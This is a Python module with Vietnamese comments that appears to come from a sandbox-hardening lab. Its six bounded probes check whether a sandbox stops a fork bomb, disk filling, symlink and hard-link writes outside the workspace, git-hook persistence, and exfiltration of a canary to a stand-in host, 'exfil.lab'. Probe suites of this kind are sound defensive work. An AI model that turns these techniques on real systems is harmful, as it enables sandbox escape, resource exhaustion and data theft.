"""Sáu probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import sys
import urllib.error
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


# Lỗi do lớp phòng thủ tạo ra khi từ chối GHI. Lỗi khác (ENOENT, EXDEV...) = probe chưa chạm tới lớp chặn.
DENIED = (errno.EROFS, errno.EPERM, errno.EACCES)


def _note(name: str, e: BaseException) -> None:
    """In errno thật ra stderr (stdout chỉ dành cho JSON) để làm bằng chứng kiểm định."""
    code = errno.errorcode.get(getattr(e, "errno", None) or 0, "-")
    print(f"[{name}] {type(e).__name__} {code}: {e}", file=sys.stderr)


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as e:                                 # EAGAIN: Resource temporarily unavailable
        _note("fork_bomb", e)
        return "blocked" if e.errno == errno.EAGAIN else f"error: {e}"   # vd. thiếu lệnh sleep ≠ bị chặn
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        _note("disk_fill", e)
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(name: str, make_link, link: str) -> str:
    if not os.path.exists(OUTSIDE):                      # thiếu file mồi → không đo được gì
        return f"error: không có file mồi {OUTSIDE}"
    try:
        make_link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError as e:
        _note(name, e)
        return "blocked" if e.errno in DENIED else f"error: {e}"   # EXDEV: khác mount, chưa thử được quyền
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through("symlink_traversal", os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through("hard_link", os.link, os.path.join(WORKSPACE, "evil_hardlink"))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return "LEAKED"
    except urllib.error.HTTPError as e:                  # 403 = egress proxy từ chối
        _note("exfiltration", e)
        return "blocked" if e.code == 403 else f"error: {e}"
    except OSError as e:
        _note("exfiltration", e)
        reason = getattr(e, "reason", e)                 # URLError bọc OSError thật trong .reason
        # ENETUNREACH = không có đường ra mạng. ECONNREFUSED (listener tắt), lỗi DNS... KHÔNG phải bị chặn.
        return "blocked" if getattr(reason, "errno", None) == errno.ENETUNREACH else f"error: {e}"


def githooks_probe() -> str:
    """Probe 6 · persistence: cài file vào .git/hooks (git sẽ chạy nó NGOÀI sandbox ở lần commit sau).

    Có giới hạn: ghi một file chú thích, tên không trùng hook nào, không bật quyền chạy, rồi xóa ngay.
    Chỉ tính "blocked" khi bị từ chối ghi (EROFS/EPERM/EACCES). Không có .git (ENOENT) là error.
    """
    path = os.path.join(os.environ.get("D24_GIT_HOOKS", os.path.abspath(".git/hooks")), "d24-probe-test")
    created = False
    try:
        with open(path, "x") as f:                       # "x": không bao giờ ghi đè file có sẵn
            created = True
            f.write("# d24 probe, vo hai\n")
        return "LEAKED"
    except OSError as e:
        _note("git_hooks", e)
        return "blocked" if e.errno in DENIED else f"error: {e}"
    finally:
        if created:
            os.remove(path)
